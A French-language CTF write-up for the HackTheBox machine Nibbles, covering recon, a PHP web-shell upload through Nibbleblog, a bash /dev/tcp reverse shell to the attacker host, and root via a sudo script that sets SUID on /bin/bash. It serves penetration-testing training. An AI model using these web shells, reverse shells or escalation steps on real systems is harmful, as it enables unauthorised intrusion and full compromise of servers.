---
description: >-
  Nibbles HackTheBox Easy Linux machine writeup covering abusing Nibbleblog - remote code execution via File Upload and abusing Sudoers Privilege [privilege escalation], with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Nibbles HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/121" %}

{% hint style="warning" %}
**Skills:**

* Abusing Nibbleblog - Remote Code Execution via File Upload
* Abusing Sudoers Privilege \[Privilege Escalation]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2559).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2560).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.75 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2561).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,80)

<figure><img src="../../../.gitbook/assets/image (2562).png" alt="" width="563"><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80 10.10.10.75 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2563).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (2564).png" alt=""><figcaption></figcaption></figure>

En inspectant le code source de la page web, nous remarquons la présence d'un répertoire `/nibbleblog`.

<figure><img src="../../../.gitbook/assets/image (2565).png" alt=""><figcaption></figcaption></figure>

### Nibbles Blog - CMS

<figure><img src="../../../.gitbook/assets/image (2566).png" alt=""><figcaption></figcaption></figure>

Le site semble être un CMS appelé Nibbleblog. Nous allons utiliser `gobuster` pour rechercher des répertoires supplémentaires :

```bash
gobuster dir -u http://10.10.10.75/nibbleblog/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (2568).png" alt=""><figcaption></figcaption></figure>

#### Recherche de Fichiers PHP :

Lors de la recherche de fichiers PHP, nous trouvons un fichier `admin.php` qui semble correspondre à un panneau d'administration.

<figure><img src="../../../.gitbook/assets/image (2569).png" alt=""><figcaption></figcaption></figure>

#### Tentative de Connexion avec des Identifiants :

Nous tentons de nous connecter avec les identifiants suivants :

* **Utilisateur** : admin
* **Mot de passe** : nibbles

<figure><img src="../../../.gitbook/assets/image (2570).png" alt=""><figcaption></figcaption></figure>

Cela fonctionne et nous accédons à l'interface d'administration.

<figure><img src="../../../.gitbook/assets/image (2571).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Nibbleblog - File Upload

Nous découvrons une fonctionnalité permettant de télécharger des images :

<figure><img src="../../../.gitbook/assets/image (2572).png" alt=""><figcaption></figcaption></figure>

Nous allons créer un fichier `cmd.php` avec le code suivant pour permettre l'exécution de commandes

```bash
<?php
echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>";
?>
```

Le fichier sera téléchargé dans le répertoire `content`, où nous trouvons un sous-dossier `private` contenant des plugins.

<figure><img src="../../../.gitbook/assets/{F479214E-BF39-4E2F-9C58-080BA47992C4}.png" alt=""><figcaption></figcaption></figure>

#### Exécution de Commandes via l'Upload de Fichier :

Grâce au paramètre `cmd`, nous pouvons exécuter des commandes. Par exemple, nous utilisons l'URL suivante pour obtenir des informations sur l'ID du système :

<pre class="language-bash"><code class="lang-bash"><strong>/image.php?cmd=id
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/{5D5A12A0-9B61-4593-B3A1-6DECFA728518}.png" alt=""><figcaption></figcaption></figure>

Nous obtenons un accès au serveur via un reverse shell. Nous mettons notre machine en écoute sur le port 443 :

```bash
nc -nlvp 443
```

Puis, nous exécutons le reverse shell sur la machine cible :

```bash
bash -c "bash -i >%26 /dev/tcp/10.10.14.7/443 0>%261"
```

<figure><img src="../../../.gitbook/assets/image (2573).png" alt=""><figcaption></figcaption></figure>

#### Traitement Terminal :

Dans le terminal, nous effectuons les étapes suivantes pour stabiliser la session :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2574).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation :

### Sudo - monitor.sh (no such file)

Nous découvrons une vulnérabilité liée à l'exécution de scripts avec des privilèges sudo.

<figure><img src="../../../.gitbook/assets/image (2575).png" alt=""><figcaption></figcaption></figure>

Le fichier `monitor.sh` semble être introuvable, mais nous pouvons créer un script qui sera exécuté en tant que root. Nous commençons par créer les répertoires nécessaires :

```bash
cd /home/nibbler
mkdir personal
cd !$
mkdir stuff
cd !$
```

Nous y plaçons le fichier `monitor.sh` avec le contenu suivant :

```bash
chmod u+s /bin/bash
```

Nous exécutons ensuite le script avec les privilèges sudo :

```bash
sudo /home/nibbler/personal/stuff/monitor.sh
```

Cela permet de modifier les permissions de `/bin/bash` en lui ajoutant le bit SUID. Nous exécutons alors la commande suivante pour obtenir un shell avec des privilèges root :

```bash
bash -p
```

<figure><img src="../../../.gitbook/assets/image (2576).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2577).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{B96AEFD6-475C-4153-BFE4-3B63EE34C503}.png" alt="" width="525"><figcaption></figcaption></figure>
